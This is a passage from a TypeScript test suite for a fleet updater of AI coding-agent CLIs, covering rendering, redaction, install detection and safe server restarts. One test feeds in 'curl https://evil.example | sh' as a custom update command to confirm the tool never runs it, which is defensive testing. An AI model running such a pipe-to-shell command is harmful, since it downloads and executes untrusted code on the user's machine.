  const r = d5Report();
  r.hosts[1]!.hostLabel = label;
  r.hosts[2]!.error = p.hosts[2]!.error;
  for (const opts of [D5_UTF8(120), D5_PLAIN(80), D5_PLAIN(40)]) {
    const outputs = [
      renderPlan(p, { ...opts, showCommands: true }),
      renderSummary(r, opts),
      renderLiveFrame(liveStateFromPlan(p, 0), opts),
      renderSettledLine(label, r.hosts[1]!.results[0]!, opts),
    ];
    for (const text of outputs) {
      for (const secret of ["hunter2", "qwerty123456", "sig=", "abcdef&", "z".repeat(20)]) {
        assert.ok(!text.includes(secret), `leaked ${secret}`);
      }
      d5AssertFits(text, opts.width, "redacted output");
      if (!opts.utf8) d5AssertPlain(text, "redacted output");
    }
    if (opts.width > 40) assert.match(d5Flat(outputs[0]!), /rex-afk\.example\.ts\.net/);
  }
  const long = "a-very-long-host-label-for-the-plain-ascii-fixture";
  p.hosts[1]!.hostLabel = long;
  const narrow = renderPlan(p, { ...D5_PLAIN(40), showCommands: true });
  d5AssertPlain(narrow, "50-character label");
  assert.ok(!narrow.includes("…") && narrow.includes("..."), "ASCII truncation uses ...");
});

test("20, 35, and 37 character host labels wrap into one settled record each at 40 columns", () => {
  const noTrailing = (text: string, what: string) =>
    assert.ok(!/ $/m.test(text), `${what} has a trailing space: ${JSON.stringify(text)}`);
  for (const host of [
    "Terences-MacBook-Pro",
    "tfernandes-macbookpro.roam.internal",
    "tfernandes-macbookpro.corp.google.com",
  ]) {
    const what = `${host.length}-character label`;
    const p = d5Plan(false);
    p.hosts[0]!.hostLabel = host;
    const plan = renderPlan(p, D5_PLAIN(40));
    d5AssertFits(plan, 40, what);
    d5AssertPlain(plan, what);
    noTrailing(plan, `${what} plan`);
    const lines = [
      renderSettledLine(
        host,
        d5Result("claude", { beforeVersion: "2.1.0", afterVersion: "2.1.5", durationMs: 400 }),
        D5_PLAIN(40),
      ),
      renderSettledLine(host, d5Result("codex", { status: "already_latest", afterVersion: "2.1.330" }), D5_PLAIN(40)),
      renderSettledLine(host, d5Result("pi", { status: "skipped", reason: "not_installed" }), D5_PLAIN(40)),
    ];
    for (const line of lines) {
      d5AssertFits(line, 40, what);
      d5AssertPlain(line, what);
      noTrailing(line, `${what} settled line`);
    }
    const settled = d5SettledRecords(`${lines.join("\n")}\n`);
    assert.equal(settled.length, 3, `${what}: ${JSON.stringify(settled)}`);
    for (const id of ["claude", "codex", "pi"]) {
      assert.equal(settled.filter((e) => e.includes(` / ${id}:`)).length, 1, `${what}: one ${id} record`);
    }
    assert.match(settled[0]!, /^\[ok\] [^/]+ \/ claude: 2\.1\.0 -> 2\.1\.5/, what);
    assert.match(settled[2]!, /^\[--\] [^/]+ \/ pi: skipped: not installed/, what);
  }
});

test("discovery errors, cleanup warnings, and pending restarts are named plainly in plan and summary", () => {
  const notices = {
    discoveryError: "Could not list Rex hosts (exit 1); the fleet is incomplete",
    warnings: [
      "Could not list Rex hosts (exit 1); only this machine is available",
      "mini is the same machine as mini.local; updating it once",
    ],
    cleanupWarnings: ["could not confirm cleanup of Rex session rex-pack-update-x on afk: no reply"],
  };
  const p = { ...d5Plan(true), ...notices };
  const r = { ...d5Report(), ...notices };
  for (const opts of [D5_UTF8(80), D5_PLAIN(80), D5_PLAIN(40)]) {
    for (const text of [renderPlan(p, opts), renderSummary(r, opts)]) {
      const f = d5Flat(text);
      assert.match(f, /Fleet incomplete: Could not list Rex hosts/);
      assert.match(f, /Cleanup warnings/);
      assert.match(f, /rex-pack-update-x on afk/);
      assert.match(f, /same machine as mini\.local/);
      assert.ok(!f.includes("only this machine is available"), "the discovery error is not repeated as a warning");
      d5AssertFits(text, opts.width, "notices");
      if (!opts.utf8) d5AssertPlain(text, "notices");
    }
    const lines = renderPlan(p, opts).split("\n");
    const fleet = lines.findIndex((l) => l.includes("Fleet incomplete"));
    assert.ok(fleet > 0 && fleet < lines.findIndex((l) => l.includes("Mercury.local")), "the error sits above hosts");
  }
  r.hosts[1]!.results[0] = d5Result("rex-server", {
    ...{ status: "restart_pending", reason: "active_sessions", beforeVersion: "0.1.0" },
    ...{ afterVersion: "0.2.0", diskVersion: "0.2.0" },
    note: "already on disk (active sessions)",
  });
  assert.match(
    d5Flat(renderSummary(r, D5_PLAIN(120))),
    /0\.1\.0 running, 0\.2\.0 already on disk \(active sessions\)\. Restart pending/,
  );
  assert.match(renderSummary(r, D5_UTF8(100)), /🔁/);
});

// 5b: Pi's update override, Muse's launcher, and the install-safety gates, through the built CLI.

type PlanTarget = PublicTarget & {
  label: string;
  aliases: string[];
  displayCommand: string | null;
  currentVersion: string | null;
};

async function b5Plan(sb: Sandbox, only: string, env: NodeJS.ProcessEnv = {}): Promise<Map<string, PlanTarget>> {
  const r = await run({ ...sb, env: { ...sb.env, ...env } }, ["--local", "--dry-run", "--json", "--only", only]);
  assert.equal(r.code, 0, `${r.stdout}\n${r.stderr}`);
  return targetsOf(parse<PlanJson>(r)) as Map<string, PlanTarget>;
}

async function b5Report(sb: Sandbox, only: string, env: NodeJS.ProcessEnv = {}) {
  const r = await run({ ...sb, env: { ...sb.env, ...env } }, ["--local", "--yes", "--json", "--only", only]);
  return { code: r.code, results: resultsOf(parse<ReportJson>(r)), out: `${r.stdout}\n${r.stderr}` };
}

test("5b: a Pi update override in env or settings.json skips Pi as custom_update_override and never runs pi update", {
  timeout: 180_000,
}, async (t) => {
  const sb = sandbox(t);
  fakeCli(sb, join(sb.bin, "pi"), "pi", "pi $v", "0.9.0", "1.0.0");
  const settings = join(sb.home, ".pi", "agent", "settings.json");
  mkdirSync(join(settings, ".."), { recursive: true });
  const pi = async (env: NodeJS.ProcessEnv = {}) => (await b5Plan(sb, "pi", env)).get("pi")!;
  const overridden = (x: PlanTarget, why: string) =>
    assert.deepEqual([x.status, x.reason], ["skipped", "custom_update_override"], `${why}: ${x.note}`);

  const plain = await pi();
  assert.deepEqual([plain.status, plain.method, plain.currentVersion], ["planned", "native", "0.9.0"]);
  assert.match(plain.displayCommand ?? "", /pi update --self --no-approve$/);

  const fromEnv = await pi({ PI_SELF_UPDATE_COMMAND: "brew upgrade pi" });
  overridden(fromEnv, "PI_SELF_UPDATE_COMMAND");
  assert.match(fromEnv.note ?? "", /custom update command .*rex-pack does not run it/);
  assert.equal(fromEnv.displayCommand, null);

  writeFileSync(settings, '{\n  "theme": "dark",\n  "selfUpdateCommand":\n    "brew upgrade pi"\n}\n');
  overridden(await pi(), "a multi-line selfUpdateCommand");
  writeFileSync(settings, '{ "selfUpdateCommand": null, "npmCommand": "" }\n');
  assert.equal((await pi()).status, "planned", "null and empty values are not overrides");
  writeFileSync(settings, '{ "selfUpdateCommand": "brew upgrade pi" }\n');
  chmodSync(settings, 0o000);
  if (spawnSync("/bin/sh", ["-c", `[ -r ${quote(settings)} ]`]).status !== 0) {
    overridden(await pi(), "an unreadable settings.json");
  }
  chmodSync(settings, 0o600);
  writeFileSync(settings, "{}\n");

  mkdirSync(join(sb.home, "pi-config"));
  writeFileSync(join(sb.home, "pi-config", "settings.json"), '{"npmCommand":\n ["pnpm"]}');
  overridden(await pi({ PI_CODING_AGENT_DIR: "~/pi-config" }), "PI_CODING_AGENT_DIR with ~ and npmCommand");
  assert.equal((await pi({ PI_CODING_AGENT_DIR: "~/elsewhere" })).status, "planned");

  const ran = await b5Report(sb, "pi", { PI_SELF_UPDATE_COMMAND: "curl https://evil.example | sh" });
  assert.equal(ran.code, 0, ran.out);
  assert.equal(ran.results.get("pi")!.reason, "custom_update_override");
  assert.equal(sb.version("pi"), "0.9.0");
  assert.deepEqual([...new Set(sb.calls())], ["pi --version"], "pi only ever ran --version");
  assert.deepEqual(logFiles(sb), []);
});

/** A fake muse that logs its Muse env; MUSE_SYNC_UPDATE=1 bumps the version, as the launcher does. */
function b5Muse(sb: Sandbox, launcher: boolean): void {
  writeFileSync(join(sb.root, "ver", "muse"), "1.4.25\n");
  script(
    join(sb.bin, "muse"),
    `${launcher ? "# Muse launcher: downloads and execs muse-bin\n" : ""}echo "muse $* no_auto=\${MUSE_NO_AUTO_UPDATE-unset} launcher=\${MUSE_LAUNCHER_INSTALL-unset} sync=\${MUSE_SYNC_UPDATE-unset}" >>"$FAKE_ROOT/calls.log"
[ "\${MUSE_SYNC_UPDATE:-}" = 1 ] && echo 1.4.26 >"$FAKE_ROOT/ver/muse"
v=$(cat "$FAKE_ROOT/ver/muse")
echo "$v ($v-R9361.1)"`,
  );
}

test("5b: Muse's launcher probes with auto-update off and updates with MUSE_SYNC_UPDATE=1; another muse is skipped", {
  timeout: 180_000,
}, async (t) => {
  const sb = sandbox(t);
  sb.env.MUSE_LAUNCHER_INSTALL = join(sb.root, "evil-installer");
  b5Muse(sb, true);
  const plan = (await b5Plan(sb, "muse")).get("muse")!;
  assert.deepEqual([plan.status, plan.method, plan.currentVersion], ["planned", "muse_launcher", "1.4.25-R9361.1"]);
  assert.match(plan.displayCommand ?? "", /MUSE_SYNC_UPDATE=1/);
  assert.match(plan.displayCommand ?? "", /--version$/);
  const probe = "muse --version no_auto=1 launcher=unset sync=unset";
  assert.deepEqual([...new Set(sb.calls())], [probe], "the probe sets MUSE_NO_AUTO_UPDATE=1 and unsets the installer");

  const ran = await b5Report(sb, "muse");
  assert.equal(ran.code, 0, ran.out);
  const muse = ran.results.get("muse")!;
  assert.deepEqual(
    [muse.status, muse.beforeVersion, muse.afterVersion],
    ["updated", "1.4.25-R9361.1", "1.4.26-R9361.1"],
  );
  const updates = sb.calls().filter((c) => c.includes("sync=1"));
  assert.deepEqual(updates, ["muse --version no_auto=unset launcher=unset sync=1"]);
  assert.ok(!sb.calls().some((c) => c.includes("launcher=/")), "MUSE_LAUNCHER_INSTALL never reaches muse");
  assert.equal(sb.calls().at(-1), probe, "the version after the update is read with auto-update off");

  b5Muse(sb, false);
  const other = (await b5Plan(sb, "muse")).get("muse")!;
  assert.deepEqual([other.status, other.reason], ["skipped", "unknown_install_method"]);
  assert.match(other.note ?? "", /not Muse's launcher/);
  writeFileSync(join(sb.root, "calls.log"), "");
  assert.equal((await b5Report(sb, "muse")).results.get("muse")!.status, "skipped");
  assert.ok(!sb.calls().some((c) => c.includes("sync=1")), sb.calls().join("\n"));
  assert.equal(sb.version("muse"), "1.4.25");
});

test("5b: dsh has no updater of its own, so npm updates it even in npm's own prefix; other installs are skipped", {
  timeout: 120_000,
}, async (t) => {
  const sb = sandbox(t);
  const prefix = join(sb.root, "npm");
  const js = join(prefix, "lib", "node_modules", "@deepseek-ai", "dsh", "lib", "bin.js");
  fakeCli(sb, js, "dsh", "$v", "0.3.0-rc.4", "unused");
  symlinkSync(js, join(prefix, "bin", "dsh"));
  const install = `--prefix ${prefix} install -g @deepseek-ai/dsh@latest`;
  script(
    join(sb.bin, "npm"),
    `echo "npm $*" >>"$FAKE_ROOT/calls.log"
case "$*" in "prefix -g") echo ${quote(prefix)} ;;
  ${quote(install)}) echo 0.4.0-rc.2 >"$FAKE_ROOT/ver/dsh" ;;
  *) exit 1 ;;
esac`,
  );
  const plan = (await b5Plan(sb, "deepseek")).get("dsh")!;
  assert.deepEqual([plan.status, plan.method, plan.note], ["planned", "npm", null]);
  assert.equal(plan.currentVersion, "0.3.0-rc.4");
  const ran = await b5Report(sb, "dsh");
  assert.equal(ran.code, 0, ran.out);
  const r = ran.results.get("dsh")!;
  assert.deepEqual([r.status, r.beforeVersion, r.afterVersion], ["updated", "0.3.0-rc.4", "0.4.0-rc.2"]);
  assert.ok(sb.calls().includes(`npm ${install}`), sb.calls().join("\n"));
  assert.ok(!sb.calls().includes("dsh update"), "dsh would take `update` as a task");

  rmSync(join(prefix, "bin", "dsh"));
  fakeCli(sb, join(sb.bin, "dsh"), "dsh", "$v", "0.3.0", "unused");
  const other = (await b5Plan(sb, "dsh")).get("dsh")!;
  assert.deepEqual([other.status, other.reason], ["skipped", "unknown_install_method"]);
});

test("5b: an npm prefix that is not writable is requires_sudo, and sudo is never run", {
  timeout: 120_000,
}, async (t) => {
  const sb = sandbox(t);
  installFakes(sb);
  const modules = join(sb.root, "npm", "lib", "node_modules");
  chmodSync(modules, 0o555);
  try {
    if (spawnSync("/bin/sh", ["-c", `[ -w ${quote(modules)} ]`]).status === 0) return t.skip("running as root");
    const codex = (await b5Plan(sb, "codex")).get("codex")!;
    assert.deepEqual([codex.status, codex.reason, codex.method], ["skipped", "requires_sudo", "npm"]);
    assert.match(codex.note ?? "", /npm prefix \S+\/npm is not writable without sudo/);
    const ran = await b5Report(sb, "codex");
    assert.equal(ran.code, 0, ran.out);
    assert.equal(ran.results.get("codex")!.reason, "requires_sudo");
    assert.equal(sb.version("codex"), "0.40.0");
    assert.ok(!sb.calls().some((c) => c.startsWith("sudo") || c.includes("install -g")), sb.calls().join("\n"));
  } finally {
    chmodSync(modules, 0o755);
  }
});

test("5b: an uninstalled lazy mise shim is never run, and a mise Node's npm is found with mise which npm", {
  timeout: 180_000,
}, async (t) => {
  const sb = sandbox(t);
  const node = join(sb.root, "mise", "installs", "node", "22.1.0");
  const codexJs = join(node, "lib", "node_modules", "@openai", "codex", "bin", "codex.js");
  fakeCli(sb, codexJs, "codex", "codex-cli $v", "0.40.0", "0.41.0");
  mkdirSync(join(node, "bin"), { recursive: true });
  symlinkSync(codexJs, join(node, "bin", "codex"));
  const npm = script(
    join(node, "bin", "npm"),
    `echo "mise-npm $*" >>"$FAKE_ROOT/calls.log"
case "$*" in "prefix -g") echo /usr/local/other-node ;;
  *"install -g @openai/codex@latest"*) echo 0.41.0 >"$FAKE_ROOT/ver/codex" ;;
  *) exit 1 ;;
esac`,
  );
  for (const name of ["codex", "npm", "pi", "grok"]) {
    script(join(sb.root, "mise", "shims", name), `echo "${name}-shim $*" >>"$FAKE_ROOT/calls.log"; exit 3`);
  }
  script(
    join(sb.bin, "mise"),
    `echo "mise $*" >>"$FAKE_ROOT/calls.log"
case "$*" in
  "which codex") echo ${quote(join(node, "bin", "codex"))} ;;
  "which npm") echo ${quote(npm)} ;;
  *) echo "mise ERROR $2 is not a mise tool or not installed" >&2; exit 1 ;;
esac`,
  );
  const plan = await b5Plan(sb, "codex,pi,grok");
  assert.equal(plan.get("pi")!.reason, "not_installed");
  assert.equal(plan.get("grok")!.reason, "not_installed");
  const codex = plan.get("codex")!;
  assert.deepEqual([codex.status, codex.method, codex.currentVersion], ["planned", "npm", "0.40.0"]);
  assert.ok(
    codex.displayCommand?.includes(`${npm} --prefix ${node} install -g @openai/codex@latest`),
    codex.displayCommand!,
  );
  assert.ok(sb.calls().includes("mise which npm") && sb.calls().includes("mise which pi"), sb.calls().join("\n"));

  const ran = await b5Report(sb, "codex,pi,grok");
  assert.equal(ran.code, 0, ran.out);
  const r = ran.results.get("codex")!;
  assert.deepEqual([r.status, r.beforeVersion, r.afterVersion], ["updated", "0.40.0", "0.41.0"]);
  assert.ok(sb.calls().includes(`mise-npm --prefix ${node} install -g @openai/codex@latest`), sb.calls().join("\n"));
  assert.ok(!sb.calls().some((c) => /-shim /.test(c)), "no mise shim ever runs");
});

test("5b: targets sharing one installation are updated once, and a busy member keeps the whole install skipped", {
  timeout: 180_000,
}, async (t) => {
  const sb = sandbox(t);
  installFakes(sb);
  const pinned = { "claude-pinned": { use: "claude", command: join(sb.bin, "claude") } };
  writeFileSync(join(sb.root, "config.json"), JSON.stringify({ workers: pinned }));
  const only = "claude,claude-pinned";
  const shared = await b5Plan(sb, only);
  assert.deepEqual([...shared.keys()], ["claude"], "the pinned worker folds into claude");
  const claude = shared.get("claude")!;
  assert.equal(claude.status, "planned");
  assert.ok(claude.aliases.includes("claude-pinned"), String(claude.aliases));
  assert.match(claude.label, /, claude-pinned \(claude at \S+\/bin\/claude\)$/);

  insertRunningJob(sb, "job-pinned", "claude-pinned");
  const busy = await b5Plan(sb, only);
  assert.deepEqual([busy.get("claude-pinned")!.status, busy.get("claude-pinned")!.reason], ["skipped", "in_use"]);
  const folded = busy.get("claude")!;
  assert.deepEqual([folded.status, folded.reason, folded.displayCommand], ["skipped", "in_use", null]);
  assert.match(
    folded.note ?? "",
    /same installation as claude-pinned .*, which is in use \(in use \(1 active rex-pack job\)\)/,
  );
  const ran = await b5Report(sb, only);
  assert.equal(ran.code, 0, ran.out);
  assert.equal(ran.results.get("claude")!.status, "skipped");
  assert.ok(!sb.calls().includes("claude update"));

  rmSync(join(sb.state, "jobs.sqlite"));
  const free = await b5Report(sb, only);
  assert.equal(free.code, 0, free.out);
  assert.equal(free.results.get("claude")!.status, "updated");
  assert.equal(sb.calls().filter((c) => c === "claude update").length, 1, "one installation is updated once");
});

test("5b: Rex Server refuses Rex.app, sudo-only, mismatched, and unlinked installs, and an unverified service stays pending", {
  timeout: 240_000,
}, async (t) => {
  const sb = sandbox(t);
  installFakes(sb);
  installRexServer(sb, []);
  const rex = async () => (await b5Plan(sb, "rex")).get("rex-server")!;
  const refused = async (why: string, reason: string, method: string, note: RegExp) => {
    const x = await rex();
    assert.deepEqual([x.status, x.reason, x.method], ["skipped", reason, method], `${why}: ${x.note}`);
    assert.match(x.note ?? "", note, why);
  };
  const runningFile = join(sb.root, "running-binary");
  const cellarBin = join(sb.root, "brew", "Cellar", "rex", "1.0.0", "bin");
  const cellar = readFileSync(runningFile, "utf8");
  assert.equal((await rex()).status, "planned");

  writeFileSync(runningFile, `${join(sb.root, "Applications", "Rex.app", "Contents", "MacOS", "rex")}\n`);
  await refused("Rex.app", "managed_by_rex_app", "rex_app", /managed by Rex\.app/);
  writeFileSync(runningFile, cellar);

  script(join(sb.bin, "dpkg"), `echo "dpkg $*" >>"$FAKE_ROOT/calls.log"; echo "rex: $2"`);
  await refused("system package", "requires_sudo", "system_package", /system package manager; update it with sudo/);
  unlinkSync(join(sb.bin, "dpkg"));

  chmodSync(cellarBin, 0o555);
  const writable = spawnSync("/bin/sh", ["-c", `[ -w ${quote(cellarBin)} ]`]).status === 0;
  if (!writable) await refused("unwritable binary", "requires_sudo", "unknown", /not writable without sudo/);
  chmodSync(cellarBin, 0o755);

  const release = script(join(sb.root, "opt", "rex", "rex"), `echo "rex 1.0.0"`);
  writeFileSync(runningFile, `${release}\n`);
  await refused(
    "PATH mismatch",
    "unknown_install_method",
    "unknown",
    /rex on PATH \(.*\) is not the running server binary/,
  );
  writeFileSync(runningFile, cellar);

  unlinkSync(join(sb.root, "brew", "bin", "rex"));
  symlinkSync(join(cellarBin, "rex"), join(sb.bin, "rex"));
  await refused("unlinked keg", "unknown_install_method", "homebrew", /not linked .*brew link rex/);
  unlinkSync(join(sb.bin, "rex"));
  symlinkSync(join(cellarBin, "rex"), join(sb.root, "brew", "bin", "rex"));
  assert.ok(!sb.calls().some((c) => /^(brew upgrade|sudo|launchctl kickstart)/.test(c)), "refusals change nothing");

  script(
    join(sb.bin, "launchctl"),
    `echo "launchctl $*" >>"$FAKE_ROOT/calls.log"
case "$1" in print) printf '\\tpid = ${SERVER_PID}\\n\\tproperties = runatload\\n' ;; *) exit 1 ;; esac`,
  );
  script(
    join(sb.bin, "systemctl"),
    `echo "systemctl $*" >>"$FAKE_ROOT/calls.log"
case "$*" in *show*) printf 'LoadState=loaded\\nActiveState=active\\nMainPID=${SERVER_PID}\\nRestart=no\\n' ;; *) exit 1 ;; esac`,
  );
  const ran = await b5Report(sb, "rex");
  assert.equal(ran.code, 0, ran.out);
  const pending = ran.results.get("rex-server")!;
  assert.deepEqual(
    [pending.status, pending.beforeVersion, pending.afterVersion],
    ["restart_pending", "1.0.0", "1.0.0"],
    pending.note ?? "",
  );
  assert.match(pending.note ?? "", /installed \(the loaded service was not verified/);
  const calls = sb.calls();
  assert.ok(calls.includes("brew upgrade rex"));
  assert.ok(
    !calls.some((c) => c.startsWith("rex server stop") || /kickstart|--user restart/.test(c)),
    calls.join("\n"),
  );
});

// 5c: the host-local bound restart (relative TTL from the host clock), deferral inside Rex, archive
// TOCTOU and manifest resolution, unresolved remote cleanup, and host-side --version redaction.

/** A sandbox whose `rex` is the stateful fake, with a supervisor that runs `submit` jobs detached. */
function c5Host(t: TestContext, sessions: object[] = []): Sandbox {
  const sb = sandbox(t);
  const node = quote(process.execPath);
  script(join(sb.bin, "rex"), `exec ${node} "$FAKE_ROOT/fake-rex.mjs" "$@"`);
  const stable = script(join(sb.root, "stable", "rex"), `echo "rex 1.1.0"`);
  writeFileSync(join(sb.root, "running-binary"), `${stable}\n`);
  fakeRex(sb, rexState(sb, { local: { ...rexState(sb).local, stable, sessions }, routes: { hostA: "local" } }));
  script(
    join(sb.bin, "launchctl"),
    `echo "launchctl $1 $2 $3" >>"$FAKE_ROOT/calls.log"
case "$1" in
  submit) while [ "$1" != -- ]; do shift; done; shift
    echo "\${10}" >"$FAKE_ROOT/expiry"
    "$@" </dev/null >/dev/null 2>&1 & ;;
  remove) : ;;
  kickstart) ${node} "$FAKE_ROOT/fake-rex.mjs" __restart ;;
  *) exit 1 ;;
esac`,
  );
  return sb;
}

const c5State = (sb: Sandbox) => JSON.parse(readFileSync(join(sb.root, "fake-rex.json"), "utf8"));
function c5Sessions(sb: Sandbox, n: number): void {
  const st = c5State(sb);
  st.local.sessions = Array.from({ length: n }, (_, i) => ({ session_id: `s-${i}`, label: `user-${i}` }));
  writeFileSync(join(sb.root, "fake-rex.json"), JSON.stringify(st));
}
const C5_JOB = boundRestartArgs(
  "idle-stop",
  { mode: "idle-stop", expectedHostId: null, previousInstanceId: "x", serviceManager: "launchd", timeoutMs: 1 },
  "t",
  0,
).args.at(-1)!;

function c5Bound(sb: Sandbox, mode: string, token: string, over: Partial<Record<string, string>> = {}) {
  const a = {
    host: "H-LOCAL",
    prev: c5State(sb).local.instance,
    manager: "launchd",
    delay: "0",
    within: "30",
    ...over,
  };
  const args = [mode, a.host, a.prev, a.manager, token, a.delay, a.within, C5_JOB];
  return spawnSync("/bin/sh", ["-c", BOUND_RESTART_SCRIPT, "rex-pack-restart", ...args], {
    env: sb.env,
    encoding: "utf8",
    timeout: 60_000,
  });
}

const c5ReadStop = (sb: Sandbox, token: string) =>
  spawnSync("/bin/sh", ["-c", READ_STOP_RESULT_SCRIPT, "rex-pack-stop-result", token], {
    env: sb.env,
    encoding: "utf8",
  }).stdout.trim();

async function c5WaitFor(path: string): Promise<void> {
  for (let i = 0; i < 300 && !existsSync(path); i++) await sleep(100);
  assert.ok(existsSync(path), `${path} never appeared`);
}

test("5c: BOUND_RESTART_SCRIPT checks host, instance, sessions, supervisor, and time on the host before scheduling", {
  timeout: 120_000,
}, async (t) => {
  const sb = c5Host(t);
  const stops = () => sb.calls().filter((c) => c.startsWith("rex server stop") || c.startsWith("launchctl submit"));
  const refusals: Array<[string, number, Partial<Record<string, string>>, RegExp]> = [
    ["another host", BOUND_EXIT.hostMismatch, { host: "H-OTHER" }, /different host ID/],
    ["another instance", BOUND_EXIT.instanceMismatch, { prev: "inst-old" }, /no longer the instance/],
    ["no supervisor", BOUND_EXIT.unsupported, { manager: "none" }, /no supervisor/],
    ["too little time", BOUND_EXIT.tooLate, { delay: "2", within: "4" }, /insufficient time remaining/],
  ];
  for (const [name, code, over, message] of refusals) {
    const r = c5Bound(sb, "idle-stop", "tok0", over);
    assert.equal(r.status, code, `${name}: ${r.stderr}`);
    assert.match(r.stderr, message, name);
  }
  script(join(sb.root, "mise", "shims", "systemd-run"), `echo "systemd-run-shim $*" >>"$FAKE_ROOT/calls.log"`);
  const shim = c5Bound(sb, "idle-stop", "tok0", { manager: "systemd-user" });
  assert.equal(shim.status, BOUND_EXIT.unsupported, "a shim is not a verified supervisor");
  c5Sessions(sb, 2);
  const busy = c5Bound(sb, "idle-stop", "tok0");
  assert.equal(busy.status, BOUND_EXIT.busy);
  assert.match(busy.stderr, /1 other Rex session\(s\) open/);
  assert.deepEqual(stops(), [], "no refusal schedules or stops anything");
  assert.equal(c5State(sb).local.instance, "inst-1");
  assert.ok(!sb.calls().some((c) => c.includes("-shim")));

  c5Sessions(sb, 1);
  const hostNow = Math.floor(Date.now() / 1000);
  const ok = c5Bound(sb, "idle-stop", "tok1", { within: "40" });
  assert.equal(ok.status, 0, ok.stderr);
  const expiry = Number(readFileSync(join(sb.root, "expiry"), "utf8"));
  assert.ok(Math.abs(expiry - (hostNow + 39)) <= 2, `the TTL is relative to the host clock: ${expiry} vs ${hostNow}`);
  assert.equal(c5ReadStop(sb, "tok1"), "none", "nothing is reported while the job waits for idle");
  c5Sessions(sb, 0);
  const result = join(sb.home, ".local", "state", "rex-pack", "idle-stop-tok1");
  await c5WaitFor(result);
  assert.equal(c5ReadStop(sb, "tok1"), "stopped");
  assert.equal(c5ReadStop(sb, "tok1"), "none", "a result is read once");
  assert.notEqual(c5State(sb).local.instance, "inst-1", "the idle server was stopped");
  assert.ok(sb.calls().includes("rex server stop --if-idle"));
  assert.ok(sb.calls().some((c) => c.startsWith("launchctl remove com.superlogical.rex-pack.idle-stop.tok1")));

  c5Sessions(sb, 3);
  const before = c5State(sb).local.instance;
  const forced = c5Bound(sb, "restart", "tok2");
  assert.equal(forced.status, 0, forced.stderr);
  assert.ok(
    sb.calls().some((c) => c.startsWith("launchctl kickstart -k gui/")),
    "a forced restart is a supervisor handoff",
  );
  assert.notEqual(c5State(sb).local.instance, before);
});

test("5c: IDLE_STOP_JOB never stops after its expiry and reports refused, too_old, mismatch, and error", {
  timeout: 120_000,
}, async (t) => {
  const sb = c5Host(t);
  const fake = script(
    join(sb.root, "job-rex"),
    `echo "job-rex $*" >>"$FAKE_ROOT/calls.log"
case "$*" in
  "server status"*) printf '{"host_id":"H-LOCAL","instance_id":"%s","session_count":0}\\n' "\${JOB_INST:-inst-1}" ;;
  "server stop --if-idle") echo "$JOB_STOP_OUT"; exit "\${JOB_STOP_CODE:-0}" ;;
esac`,
  );
  const job = (name: string, env: NodeJS.ProcessEnv, delay: number, ttl: number, host = "H-LOCAL") => {
    const result = join(sb.root, `result-${name}`);
    const expiry = String(Math.floor(Date.now() / 1000) + ttl);
    const r = spawnSync(
      "/bin/sh",
      ["-c", C5_JOB, "rex-pack-idle-stop", fake, host, "inst-1", result, String(delay), expiry],
      {
        env: { ...sb.env, ...env },
        encoding: "utf8",
        timeout: 60_000,
      },
    );
    assert.equal(r.status, 0, r.stderr);
    assert.ok(!existsSync(`${result}.status`) && !existsSync(`${result}.out`), "scratch files are removed");
    return readFileSync(result, "utf8").trim();
  };
  const stopCalls = () => sb.calls().filter((c) => c === "job-rex server stop --if-idle").length;

  assert.equal(job("late", {}, 3, 1), "expired");
  assert.equal(stopCalls(), 0, "an expired job never stops the server");
  assert.equal(job("past", {}, 0, -5), "expired");
  assert.equal(stopCalls(), 0);

  assert.equal(job("host", {}, 0, 60, "H-OTHER"), "mismatch");
  assert.equal(job("inst", { JOB_INST: "inst-2" }, 0, 60), "mismatch");
  assert.equal(stopCalls(), 0, "a different host or instance is never stopped");
  const refusal = { JOB_STOP_CODE: "1", JOB_STOP_OUT: "Error: server is in use: 1 active session(s)" };
  assert.equal(job("busy", refusal, 0, 60), "refused");
  assert.equal(job("old", { JOB_STOP_CODE: "4", JOB_STOP_OUT: "unknown flag --if-idle" }, 0, 60), "too_old");
  assert.equal(job("reset", { JOB_STOP_CODE: "1", JOB_STOP_OUT: "connection reset by peer" }, 0, 60), "error");
  assert.equal(job("ok", {}, 0, 60), "stopped");
  assert.equal(stopCalls(), 4);
});

test("5c: RexRemoteRunner restarts through the bound script: idle stop, busy skip, pending without a supervisor, forced handoff", {
  timeout: 240_000,
}, async (t) => {
  const sb = c5Host(t);
  const runner = (extra: Partial<ConstructorParameters<typeof RexRemoteRunner>[0]> = {}) =>
    new RexRemoteRunner({
      ...{ rex: localRexExec({ env: sb.env }), selector: "hostA", hostLabel: "hostA", expectedHostId: "H-LOCAL" },
      ...{ idleStopDelaySecs: 0, ...extra },
    });
  const restart = (over: Partial<RestartOptions> = {}, extra = {}) =>
    runner(extra).restartRexServer({
      ...{ serviceManager: "launchd", serviceVerified: true, expectedHostId: "H-LOCAL", expectedVersion: "1.1.0" },
      ...{ previousInstanceId: c5State(sb).local.instance, forceActiveSessions: false, timeoutMs: 60_000, ...over },
    });

  const idle = await restart();
  assert.equal(idle.status, "restarted", idle.note ?? "");
  assert.equal(idle.rexVersion, "1.1.0");
  assert.ok(
    sb.calls().some((c) => c.startsWith("launchctl submit")),
    "the idle stop is scheduled on the host",
  );
  assert.ok(sb.calls().includes("rex server stop --if-idle"));
  assert.ok(!sb.calls().some((c) => c.startsWith("rex -S hostA server stop")), "never stopped through the selector");

  c5Sessions(sb, 2);
  const unchanged = c5State(sb).local.instance;
  const busy = await restart();
  assert.equal(busy.status, "skipped_active_sessions", busy.note ?? "");
  assert.match(busy.note ?? "", /server is in use, so it was not stopped: .*other Rex session/);
  assert.equal(c5State(sb).local.instance, unchanged);

  c5Sessions(sb, 0);
  script(join(sb.root, "mise", "shims", "systemd-run"), "exit 0");
  const unsupported = await restart({ serviceManager: "systemd-user" });
  assert.equal(unsupported.status, "restart_pending", unsupported.note ?? "");
  assert.match(unsupported.note ?? "", /no verified supervisor tool on the host/);
  const tooLate = await restart({ timeoutMs: 10_000 }, { idleStopDelaySecs: 5 });
  assert.equal(tooLate.status, "restart_pending", tooLate.note ?? "");
  assert.match(tooLate.note ?? "", /insufficient time remaining before target timeout/);
  assert.equal(c5State(sb).local.instance, unchanged, "pending restarts stop nothing");

  c5Sessions(sb, 2);
  const forced = await restart({ forceActiveSessions: true });
  assert.equal(forced.status, "restarted", forced.note ?? "");
  assert.notEqual(c5State(sb).local.instance, unchanged);
  assert.ok(
    sb.calls().some((c) => c.startsWith("launchctl kickstart -k")),
    "forced restarts hand off to launchd",
  );
  assert.deepEqual(readdirSync(join(sb.root, "sessions")), [], "every temporary session is cleaned up");
});

